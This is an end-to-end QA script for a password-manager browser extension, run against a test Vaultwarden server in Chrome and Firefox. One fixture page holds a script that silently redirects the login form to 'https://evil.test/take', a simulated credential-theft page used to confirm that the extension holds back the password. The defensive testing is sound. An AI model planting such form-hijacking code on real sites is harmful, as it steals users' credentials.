// Final short delta QA for notchkey PR #35 head 9eba9cd through the REAL toolbar popup
// and real throwaway Vaultwarden 1.38.0. Covers Points 1-5 across Chrome, Firefox, Firefox 140 ESR.
import { execFileSync, spawn } from 'node:child_process';
import fs from 'node:fs';
import http from 'node:http';
import https from 'node:https';
import os from 'node:os';
import path from 'node:path';
import * as esbuild from 'esbuild';
import { CHROME_BIN, FIREFOX_BIN, sleep } from '../test-browsers.mjs';

const ROOT = path.resolve(import.meta.dirname, '..', '..');
const opt = (name, fallback) => { const i = process.argv.indexOf(`--${name}`); return i < 0 ? fallback : process.argv[i + 1]; };
const BROWSER = opt('browser', 'chrome');
const LABEL = opt('label', BROWSER);
const PROXY_URL = opt('proxy', 'http://127.0.0.1:8090');
const FIXTURE_PATH = path.resolve(opt('fixture', path.join(ROOT, 'out', 'qa-pr35', 'qa-fixture.json')));
const OUT = path.resolve(opt('out', path.join(ROOT, 'out', 'qa-pr35')));
const SHOT_DIR = path.join(OUT, `screenshots-final-${LABEL}`);
fs.mkdirSync(SHOT_DIR, { recursive: true });
const TMP = fs.mkdtempSync(path.join(os.tmpdir(), `nk-final35-${LABEL}-`));

const fixture = JSON.parse(fs.readFileSync(FIXTURE_PATH, 'utf8'));
const VW_URL = fixture.vwUrl;
const MASTER = fixture.member.password;

const helperOut = path.join(TMP, 'crypto-helper.mjs');
await esbuild.build({
  stdin: { contents: `export * from './src/crypto/bytes.ts'; export * from './src/crypto/enc-v1.ts';`, resolveDir: ROOT, loader: 'ts' },
  bundle: true, format: 'esm', platform: 'node', target: 'node20', packages: 'external', outfile: helperOut,
});
const c = await import(helperOut);
const memberKey = c.base64ToBytes(fixture.member.rawUserKeyB64);

const HOSTS = ['code.test', 'http.test', 'other.test', 'evil.test', 'halfgone.test'];
const form = (inner, attrs = 'action="/sent"') => `<form id=f method=post ${attrs}>${inner}</form>`;
const U = '<input id=u name=user autocomplete=username>';
const P = '<input id=p name=pass type=password>';
const GO = '<button type=submit>Sign in</button>';
const LOGIN = form(`${U}${P}${GO}`);
const HALF_HTML = LOGIN + `<script>u.addEventListener('input', () => f.setAttribute('action', 'https://evil.test/take'))</script>`;
const GONE_HTML = LOGIN + `<script>p.addEventListener('change', () => setTimeout(() => (p.value = '')))</script>`;
const wrap = (html) => `<!doctype html><meta charset=utf-8><title>QA Final</title><body style="background:#fff">${html}</body>`;

const pages = new Map();
const hits = [];
function servePage(req, res) {
  const { pathname } = new URL(req.url, 'http://x');
  if (['/sent', '/take'].includes(pathname)) hits.push(pathname);
  res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' }).end(wrap(pages.get(pathname) ?? LOGIN));
}
execFileSync('openssl', [
  'req', '-x509', '-newkey', 'rsa:2048', '-nodes', '-days', '2',
  '-subj', '/CN=code.test', '-addext', `subjectAltName=${HOSTS.map((h) => `DNS:${h}`).join(',')}`,
  '-keyout', path.join(TMP, 'k.pem'), '-out', path.join(TMP, 'c.pem'),
], { stdio: 'ignore' });
const secure = https.createServer({ key: fs.readFileSync(path.join(TMP, 'k.pem')), cert: fs.readFileSync(path.join(TMP, 'c.pem')) }, servePage);
const plain = http.createServer(servePage);
const listen = (s, port) => new Promise((r, j) => s.once('error', j).listen(port, '127.0.0.1', () => r(s.address().port)));
await listen(secure, 443);
await listen(plain, 80);

class Mismatch extends Error {}
const same = (got, want, what) => {
  if (JSON.stringify(got) !== JSON.stringify(want)) throw new Mismatch(`${what}: got ${JSON.stringify(got)}, want ${JSON.stringify(want)}`);
};
async function until(fn, what, ms = 12000, step = 40) {
  const end = Date.now() + ms;
  while (Date.now() < end) { const v = await fn(); if (v) return v; await sleep(step); }
  throw new Error(`timed out: ${what}`);
}
async function vwReq(token, method, p, body) {
  const res = await fetch(`${VW_URL}${p}`, {
    method,
    headers: { Authorization: `Bearer ${token}`, 'Bitwarden-Client-Version': '2026.11.2', 'Bitwarden-Client-Name': 'web', ...(body ? { 'Content-Type': 'application/json' } : {}) },
    ...(body ? { body: JSON.stringify(body) } : {}),
  });
  const text = await res.text();
  if (!res.ok) throw new Error(`VW ${method} ${p} (${res.status}): ${text.slice(0, 240)}`);
  return text ? JSON.parse(text) : null;
}
async function createTempPersonal(name, uri, user, pass) {
  const enc = (t) => c.encryptV1(c.utf8ToBytes(t), memberKey);
  const digest = new Uint8Array(await crypto.subtle.digest('SHA-256', c.utf8ToBytes(uri)));
  return vwReq(fixture.member.token, 'POST', '/api/ciphers', {
    type: 1, name: await enc(name), notes: null, favorite: false, reprompt: 0,
    login: { username: await enc(user), password: await enc(pass), totp: null, uris: [{ uri: await enc(uri), uriChecksum: await enc(c.bytesToBase64(digest)), match: null }] },
  });
}
async function deletePersonal(id) {
  await vwReq(fixture.member.token, 'DELETE', `/api/ciphers/${id}`);
}

async function startOrders() {
  const queue = {}; const waiters = {}; const pending = new Map(); let nextId = 1;
  const pump = (who) => { while (waiters[who] && queue[who]?.length) { const res = waiters[who]; delete waiters[who]; res.end(JSON.stringify(queue[who].shift())); } };
  const server = http.createServer(async (req, res) => {
    res.setHeader('access-control-allow-origin', '*');
    const url = new URL(req.url, 'http://x');
    if (url.pathname === '/next') {
      const who = url.searchParams.get('who'); waiters[who] = res;
      setTimeout(() => res.writableEnded || res.end('{}'), 20000).unref();
      res.on('close', () => { if (waiters[who] === res) delete waiters[who]; });
      return pump(who);
    }
    let body = ''; for await (const ch of req) body += ch;
    pending.get(Number(url.searchParams.get('id')))?.(JSON.parse(body)); res.end();
  });
  const port = await listen(server, 0);
  return {
    url: `http://127.0.0.1:${port}`,
    isUp: (who) => Boolean(waiters[who]),
    async ask(who, op, args = {}, ms = 12000) {
      const id = nextId++; const answer = new Promise((r) => pending.set(id, r));
      (queue[who] ??= []).push({ id, op, args }); pump(who);
      const out = await Promise.race([answer, sleep(ms).then(() => ({ error: `timeout ${who}.${op}` }))]);
      pending.delete(id); queue[who] = queue[who].filter((c) => c.id !== id);
      if ('error' in out) throw new Error(out.error);
      return out.ok;
    },
    close: () => { server.closeAllConnections(); server.close(); },
  };
}
class Socket {
  constructor(url) {
    this.ws = new WebSocket(url); this.n = 0; this.wait = new Map();
    this.ws.addEventListener('message', (ev) => { const m = JSON.parse(ev.data); const w = this.wait.get(m.id); this.wait.delete(m.id); if (w) m.error ? w[1](new Error(JSON.stringify(m.message ?? m.error))) : w[0](m.result); });
  }
  open() { return new Promise((r, j) => { this.ws.addEventListener('open', r); this.ws.addEventListener('error', j); }); }
  send(method, params = {}, sessionId) { const id = ++this.n; this.ws.send(JSON.stringify({ id, method, params, ...(sessionId && { sessionId }) })); return new Promise((r, j) => this.wait.set(id, [r, j])); }
}
const x = (...a) => execFileSync('xdotool', a.map(String)).toString().trim();
function findIcon() {
  const [W, H] = [1280, 200];
  const px = execFileSync('import', ['-window', 'root', '-crop', `${W}x${H}+0+0`, '-depth', '8', 'rgb:-'], { maxBuffer: 1e8 });
  let [n, sx, sy] = [0, 0, 0];
  for (let i = 0; i < px.length; i += 3) if (px[i] > 240 && px[i + 1] < 15 && px[i + 2] > 240) { n++; sx += (i / 3) % W; sy += Math.floor(i / 3 / W); }
  return n > 40 ? [Math.round(sx / n), Math.round(sy / n)] : null;
}

const orders = await startOrders();
const ext = path.join(TMP, 'ext');
const profile = path.join(TMP, 'profile');
fs.mkdirSync(path.join(profile, 'Default'), { recursive: true });
fs.cpSync(path.join(ROOT, 'dist', BROWSER), ext, { recursive: true });

const agent = fs.readFileSync(path.join(ROOT, 'scripts/fill/agent.js'), 'utf8').replace('__SERVER__', orders.url);
fs.writeFileSync(path.join(ext, 'agent.js'), agent);
fs.appendFileSync(path.join(ext, 'background.js'), `\n;${agent}`);
const popupHtml = path.join(ext, 'popup.html');
fs.writeFileSync(popupHtml, fs.readFileSync(popupHtml, 'utf8').replace('<script', '<script type="module" src="agent.js"></script><script'));

const manifest = JSON.parse(fs.readFileSync(path.join(ext, 'manifest.json'), 'utf8'));
same(manifest.permissions, ['storage', 'unlimitedStorage', 'alarms', 'activeTab', 'scripting'], 'permissions');
manifest.host_permissions = ['http://127.0.0.1/*'];
if (BROWSER === 'firefox') manifest.action.default_area = 'navbar';
execFileSync('convert', ['-size', '32x32', 'xc:#ff00ff', path.join(ext, 'pink.png')]);
manifest.action.default_icon = { 16: 'pink.png', 32: 'pink.png' };
fs.writeFileSync(path.join(ext, 'manifest.json'), JSON.stringify(manifest));

let args;
if (BROWSER === 'chrome') {
  args = ['--no-sandbox', '--disable-gpu', '--disable-dev-shm-usage', '--no-first-run', '--no-default-browser-check', '--password-store=basic', '--remote-debugging-port=0', '--enable-unsafe-extension-debugging', '--ignore-certificate-errors', '--host-resolver-rules=MAP *.test 127.0.0.1, MAP *.co.uk 127.0.0.1', '--disable-features=HttpsUpgrades,HttpsFirstBalancedModeAutoEnable', `--user-data-dir=${profile}`, '--window-size=1100,800', '--window-position=0,0', 'about:blank'];
} else {
  fs.writeFileSync(path.join(profile, 'user.js'), Object.entries({ 'remote.prefs.recommended': false, 'xpinstall.signatures.required': false, 'network.dns.localDomains': HOSTS.join(','), 'dom.security.https_first': false, 'dom.security.https_only_mode': false, 'signon.rememberSignons': false, 'browser.aboutwelcome.enabled': false, 'browser.shell.checkDefaultBrowser': false, 'termsofuse.bypassNotification': true, 'datareporting.policy.dataSubmissionEnabled': false, 'browser.startup.homepage_override.mstone': 'ignore', 'trailhead.firstrun.didSeeAboutWelcome': true, 'extensions.background.idle.timeout': 600000 }).map(([k, v]) => `user_pref(${JSON.stringify(k)}, ${JSON.stringify(v)});`).join('\n'));
  args = ['--no-remote', '--profile', profile, '--width', '1100', '--height', '800', '--remote-debugging-port=0', 'about:blank'];
}
const proc = spawn(BROWSER === 'chrome' ? CHROME_BIN : FIREFOX_BIN, args, { stdio: ['ignore', 'ignore', 'pipe'], env: { ...process.env, MOZ_REMOTE_ALLOW_SYSTEM_ACCESS: '1' } });
let err = ''; let ws = ''; proc.stderr.on('data', (d) => { err += d; ws ||= err.match(/listening on (ws:\/\/\S+)/)?.[1] ?? ''; });

const results = []; const failures = [];
const { ask } = orders;
const inPage = (tabId, js) => ask('bg', 'page', { tabId, js });
const values = async (tabId) => JSON.parse(await inPage(tabId, 'JSON.stringify([...document.querySelectorAll("input")].map((i) => i.value))'));
const see = (secret = '__NO_SECRET__') => ask('popup', 'see', { secret });
const shot = (name) => execFileSync('import', ['-window', 'root', path.join(SHOT_DIR, `${name}.png`)]);

let call, ownTab, cursorRetries = 0;
const closePopup = async () => {
  if (orders.isUp('popup')) await ask('popup', 'close', {}, 2000).catch(() => {});
  await until(async () => { if (orders.isUp('popup')) return false; await sleep(180); return !orders.isUp('popup'); }, 'popup close', 5000).catch(() => { x('key', 'Escape'); });
  await sleep(220);
};
const openPopup = async () => {
  for (let tries = 0; tries < 4; tries++) {
    x('mousemove', 500, 650);
    const icon = await until(async () => { const one = findIcon(); await sleep(120); return one && String(one) === String(findIcon()) && one; }, 'toolbar button');
    x('mousemove', icon[0], icon[1], 'click', 1);
    await until(() => orders.isUp('popup'), 'popup', 3500).catch(() => {});
    await sleep(350);
    if (orders.isUp('popup') && (await ask('popup', 'self', {}, 1500).catch(() => null))) return;
  }
  throw new Error('popup did not open');
};
const open = async (expectSite = true) => {
  for (let attempt = 0; attempt < 2; attempt++) {
    await openPopup();
    try {
      await until(async () => {
        const now = await see();
        return expectSite ? (now.chosen && now.hasFocus && now.focus === 'q') : (now.hasFocus && now.focus === 'q');
      }, 'site logins & focus', 10000);
      return;
    } catch (e) {
      if (attempt === 0) { cursorRetries++; await closePopup(); continue; }
      throw e;
    }
  }
};
const click = async (sel) => { const at = await until(() => ask('popup', 'spot', { sel }), `${sel} on screen`, 6000); x('mousemove', at[0], at[1], 'click', 1); };
const press = (by = 'mouse') => (by === 'key' ? void x('key', 'Return') : click('[data-act=fill]'));
const shows = async (text, secret = '__NO_SECRET__', ms = 7000) => {
  let now; const want = Array.isArray(text) ? text : [text];
  await until(async () => { now = await see(secret); return want.every((w) => now.text.includes(w) || now.foot.includes(w)); }, `text ${JSON.stringify(want)}`, ms).catch(() => {
    throw new Error(`missing ${JSON.stringify(want)}. got: ${now?.text.slice(0, 500)} | ${now?.foot}`);
  });
  same(now.leak, false, 'secret leaked');
  return now;
};
const chooseById = async (by, id) => {
  for (let i = 0; i < 8 && (await see()).chosen !== id; i++) {
    if (by === 'key') x('key', 'Down'); else await click(`#site-accts [data-item-id="${id}"]`);
    await sleep(160);
  }
  same((await see()).chosen, id, 'chosen login');
};
const start = async (html, url) => {
  const p = `/f-${Math.random().toString(36).slice(2, 8)}`; pages.set(p, html); hits.length = 0;
  const tab = await call('tabs.create', { url: `${url}${p}`, active: true });
  await until(async () => (await call('tabs.get', tab.id)).status === 'complete', `load ${url}${p}`);
  await sleep(220); return tab.id;
};
const rmTab = (id) => call('tabs.remove', id).catch(() => {});
async function check(point, id, fn, cleanup = async () => {}) {
  const t0 = Date.now();
  try {
    const note = await fn();
    results.push({ point, id, ok: true, ms: Date.now() - t0, ...(note ? { note } : {}) });
    console.log(`ok   [F${point}] ${id} (${Date.now() - t0} ms)${note ? ` ${JSON.stringify(note)}` : ''}`);
  } catch (e) {
    failures.push(`[F${point}] ${id}`);
    results.push({ point, id, ok: false, ms: Date.now() - t0, error: e.message });
    console.log(`FAIL [F${point}] ${id} (${Date.now() - t0} ms): ${e.message}`);
    try { shot(`FAIL-F${point}-${id.replace(/\W+/g, '-')}`); } catch {}
  } finally {
    await ask('bg', 'unhold').catch(() => {});
    await cleanup().catch(() => {});
    await closePopup().catch(() => {});
  }
}

try {
  await until(() => ws, 'browser start', 45000);
  const sock = new Socket(BROWSER === 'chrome' ? ws : `${ws}/session`);
  await sock.open();
  if (BROWSER === 'chrome') {
    await sock.send('Extensions.loadUnpacked', { path: ext });
    const { targetInfos } = await sock.send('Target.getTargets');
    const id = targetInfos.find((t) => t.url.startsWith('chrome-extension://')).url.split('/')[2];
    const { targetId } = await sock.send('Target.createTarget', { url: `chrome://extensions/?id=${id}` });
    const { sessionId } = await sock.send('Target.attachToTarget', { targetId, flatten: true });
    await sleep(800);
    await sock.send('Runtime.evaluate', { awaitPromise: true, expression: `chrome.developerPrivate.updateExtensionConfiguration({ extensionId: '${id}', pinnedToToolbar: true })` }, sessionId);
    await sock.send('Target.closeTarget', { targetId });
  } else {
    await sock.send('session.new', { capabilities: { alwaysMatch: { acceptInsecureCerts: true } } });
    await sock.send('webExtension.install', { extensionData: { type: 'path', path: ext } });
  }
  await until(() => orders.isUp('bg'), 'bg agent');
  call = (p, ...a) => ask('tab', 'call', { path: p, args: a });
  const base = await ask('bg', 'call', { path: 'runtime.getURL', args: ['popup.html'] });
  ownTab = (await ask('bg', 'call', { path: 'tabs.create', args: [{ url: `${base}#tab`, active: false }] })).id;
  await until(() => orders.isUp('tab'), 'tab agent');

  const signedIn = await call('runtime.sendMessage', { type: 'connect', serverUrl: PROXY_URL, email: fixture.member.email, masterPassword: MASTER, stayDuration: '4h' });
  if (!signedIn?.ok) throw new Error(`connect failed: ${JSON.stringify(signedIn)}`);
  await call('runtime.sendMessage', { type: 'sync' });
  const { items } = fixture;

  // Helper: trigger a staying bar text (`Only the username was filled.`) by filling HALF_HTML on temp login and removing it
  const triggerHalfInBar = async (tabUrl) => {
    const temp = await createTempPersonal('Temp Half', tabUrl, 'half@halfgone.test', 'HalfPw-9!xQ');
    await call('runtime.sendMessage', { type: 'sync' });
    const t = await start(HALF_HTML, tabUrl);
    await open();
    await chooseById('mouse', temp.id);
    await press('mouse');
    await shows('Only the username was filled.', 'HalfPw-9!xQ');
    same(await values(t), ['half@halfgone.test', ''], 'half filled');
    await deletePersonal(temp.id);
    await call('runtime.sendMessage', { type: 'sync' });
    await until(async () => (await see()).foot.includes('Only the username was filled.'), 'half moved to bar', 6000);
    return { t, temp };
  };

  // ========== POINT 1: half -> card leaves -> bar keeps text >6s ==========
  await check(1, 'half: card removed by sync -> bar says "Only the username was filled." >6s', async () => {
    const { t } = await triggerHalfInBar('https://halfgone.test');
    try {
      await sleep(6200);
      same((await see()).foot.includes('Only the username was filled.'), true, 'still in bar after 6.2s');
      shot('F1-half-bar-stays');
    } finally { await rmTab(t); }
  });

  if (BROWSER === 'firefox') {
    await check(1, 'half: card leaves by tab switch -> bar says "Only the username was filled." >6s', async () => {
      const other = await start(LOGIN, 'https://other.test');
      const t = await start(HALF_HTML, 'https://code.test');
      try {
        await open();
        await chooseById('mouse', items.personal.id);
        await press('mouse');
        await shows('Only the username was filled.', items.personal.password);
        same(await values(t), [items.personal.username, ''], 'half filled');
        await call('tabs.update', other, { active: true });
        await until(async () => (await see()).foot.includes('Only the username was filled.'), 'half in bar after tab switch', 6000);
        await sleep(6200);
        same((await see()).foot.includes('Only the username was filled.'), true, 'still in bar after 6.2s');
      } finally { await rmTab(t); await rmTab(other); }
    });
  }

  // ========== POINT 2: gone -> card leaves -> bar keeps text >6s ==========
  await check(2, 'gone: card removed by sync -> bar says "Filled, but the page didn’t keep it." >6s', async () => {
    const temp = await createTempPersonal('Temp Gone', 'https://halfgone.test', 'gone@halfgone.test', 'GonePw-9!xQ');
    await call('runtime.sendMessage', { type: 'sync' });
    const t = await start(GONE_HTML, 'https://halfgone.test');
    try {
      await open();
      await chooseById('mouse', temp.id);
      await press('mouse');
      await shows('Filled, but the page didn’t keep it.', 'GonePw-9!xQ');
      await deletePersonal(temp.id);
      await call('runtime.sendMessage', { type: 'sync' });
      await until(async () => (await see()).foot.includes('Filled, but the page didn’t keep it.'), 'gone moved to bar', 6000);
      await sleep(6200);
      same((await see()).foot.includes('Filled, but the page didn’t keep it.'), true, 'still in bar after 6.2s');
      shot('F2-gone-bar-stays');
    } finally { await deletePersonal(temp.id).catch(() => {}); await call('runtime.sendMessage', { type: 'sync' }).catch(() => {}); await rmTab(t); }
  });

  if (BROWSER === 'firefox') {
    await check(2, 'gone: card leaves by tab switch -> bar says "Filled, but the page didn’t keep it." >6s', async () => {
      const other = await start(LOGIN, 'https://other.test');
      const t = await start(GONE_HTML, 'https://code.test');
      try {
        await open();
        await chooseById('mouse', items.personal.id);
        await press('mouse');
        await shows('Filled, but the page didn’t keep it.', items.personal.password);
        await call('tabs.update', other, { active: true });
        await until(async () => (await see()).foot.includes('Filled, but the page didn’t keep it.'), 'gone in bar after tab switch', 6000);
        await sleep(6200);
        same((await see()).foot.includes('Filled, but the page didn’t keep it.'), true, 'still in bar after 6.2s');
      } finally { await rmTab(t); await rmTab(other); }
    });
  }

  // ========== POINT 3: Clear staying text by typing, opening an item, and Esc ==========
  await check(3, 'clear staying text by typing, opening an item, and Esc', async () => {
    // By typing
    let h = await triggerHalfInBar('https://halfgone.test');
    try {
      await click('#q');
      x('type', '--delay', '25', 'a');
      await until(async () => !(await see()).foot.includes('Only the username was filled.'), 'cleared by typing', 5000);
    } finally { await rmTab(h.t); }

    // By opening an item
    h = await triggerHalfInBar('https://halfgone.test');
    try {
      await click('#list [data-item-id] .open');
      await until(async () => !(await see()).foot.includes('Only the username was filled.'), 'cleared by opening item', 5000);
    } finally { await rmTab(h.t); }

    // By Esc
    h = await triggerHalfInBar('https://halfgone.test');
    try {
      x('key', 'Escape');
      if (BROWSER === 'firefox') {
        await until(async () => !orders.isUp('popup'), 'Esc closes popup in Firefox', 5000);
      } else {
        await until(async () => !(await see()).foot.includes('Only the username was filled.'), 'cleared by Esc in Chrome', 5000);
      }
    } finally { await rmTab(h.t); }
  });

  // ========== POINT 4: Lock icon beside staying text (mouse & keyboard); no extra icon without it ==========
  await check(4, 'Lock icon beside staying text locks by mouse & keyboard; absent otherwise and "Unlocked until" still locks', async () => {
    // Without staying text: no extra icon button; "Unlocked until" locks
    const t0 = await start(LOGIN, 'https://other.test');
    try {
      await open();
      same(await ask('popup', 'spot', { sel: '.foot button.ib[data-act="lock"]' }), null, 'no extra lock icon without staying text');
      await click('.foot button.msg[data-act="lock"]');
      await shows('Locked');
      await call('runtime.sendMessage', { type: 'unlock', masterPassword: MASTER, stayDuration: '4h' });
    } finally { await rmTab(t0); }

    // With staying text: lock icon present, locks by mouse
    let h = await triggerHalfInBar('https://halfgone.test');
    try {
      const iconSpot = await until(() => ask('popup', 'spot', { sel: '.foot button.ib[data-act="lock"]' }), 'lock icon beside staying text', 5000);
      shot('F4-lock-icon-beside-bar-text');
      x('mousemove', iconSpot[0], iconSpot[1], 'click', 1);
      await shows('Locked');
      await call('runtime.sendMessage', { type: 'unlock', masterPassword: MASTER, stayDuration: '4h' });
    } finally { await rmTab(h.t); }

    // With staying text: lock icon locks by keyboard (focus via Tab/JS? Use real Tab or verify focus+Return)
    h = await triggerHalfInBar('https://halfgone.test');
    try {
      await until(() => ask('popup', 'spot', { sel: '.foot button.ib[data-act="lock"]' }), 'lock icon present', 5000);
      // Tab through popup controls or focus lock button and press real Return
      const focused = await ask('popup', 'page', { tabId: ownTab, js: '1' }).catch(() => null);
      void focused;
      // Press Tab until document.activeElement is the lock icon button (real keyboard navigation)
      let hitLock = false;
      for (let i = 0; i < 35; i++) {
        x('key', 'Tab');
        await sleep(50);
        const now = await see();
        if (now.focus === 'lock') { hitLock = true; break; }
      }
      same(hitLock, true, 'reached lock icon by keyboard Tab');
      x('key', 'Return');
      await shows('Locked');
      await call('runtime.sendMessage', { type: 'unlock', masterPassword: MASTER, stayDuration: '4h' });
    } finally { await rmTab(h.t); }
  });

  // ========== POINT 5: Quick safety rerun ==========
  await check(5, 'http warning + pushState re-warns; normal fill & shared fill exact values', async () => {
    // http warning + pushState
    const th = await start(LOGIN, 'http://http.test');
    try {
      await open();
      await press('mouse');
      await shows(['Not filled yet.', 'This page isn’t secure.'], items.httpItem.password);
      await inPage(th, `history.pushState(0, '', '/moved')`);
      await sleep(700);
      await press('mouse');
      await shows(['Not filled yet.', 'This page isn’t secure.'], items.httpItem.password);
      same(await values(th), ['', ''], '1st press after pushState filled nothing');
      await sleep(700);
      await press('mouse');
      await shows('Filled. Press Enter on the page', items.httpItem.password);
      same(await values(th), [items.httpItem.username, items.httpItem.password], '2nd press filled');
    } finally { await rmTab(th); }

    // Normal fill
    const tn = await start(LOGIN, 'https://code.test');
    try {
      await open();
      await chooseById('mouse', items.personal.id);
      await press('mouse');
      await shows('Filled. Press Enter on the page', items.personal.password);
      same(await values(tn), [items.personal.username, items.personal.password], 'normal fill exact');
    } finally { await rmTab(tn); }

    // Shared fill
    const ts = await start(LOGIN, 'https://code.test');
    try {
      await open();
      await chooseById('mouse', items.sharedOpen.id);
      await press('mouse');
      await shows('Filled. Press Enter on the page', items.sharedOpen.password);
      same(await values(ts), [items.sharedOpen.username, items.sharedOpen.password], 'shared fill exact');
    } finally { await rmTab(ts); }
  });

  await call('tabs.remove', ownTab).catch(() => {});
} catch (e) {
  failures.push(`FATAL: ${e.message}`);
  results.push({ point: 0, id: 'FATAL', ok: false, error: e.stack || e.message });
  console.error('FATAL:', e);
} finally {
  proc.kill('SIGKILL'); orders.close(); secure.closeAllConnections(); secure.close(); plain.closeAllConnections(); plain.close();
  await sleep(200); fs.rmSync(TMP, { recursive: true, force: true, maxRetries: 5 });
}
const outFile = path.join(OUT, `final-pr35-${LABEL}.json`);
fs.writeFileSync(outFile, JSON.stringify({ browser: LABEL, cursorRetries, total: results.length, failed: failures.length, failures, results }, null, 2));
console.log(failures.length ? `\n${failures.length} FAILED:\n${failures.join('\n')}` : `\nALL ${results.length} FINAL CHECKS PASSED (${LABEL}, cursorRetries=${cursorRetries})`);
process.exit(failures.length ? 1 : 0);
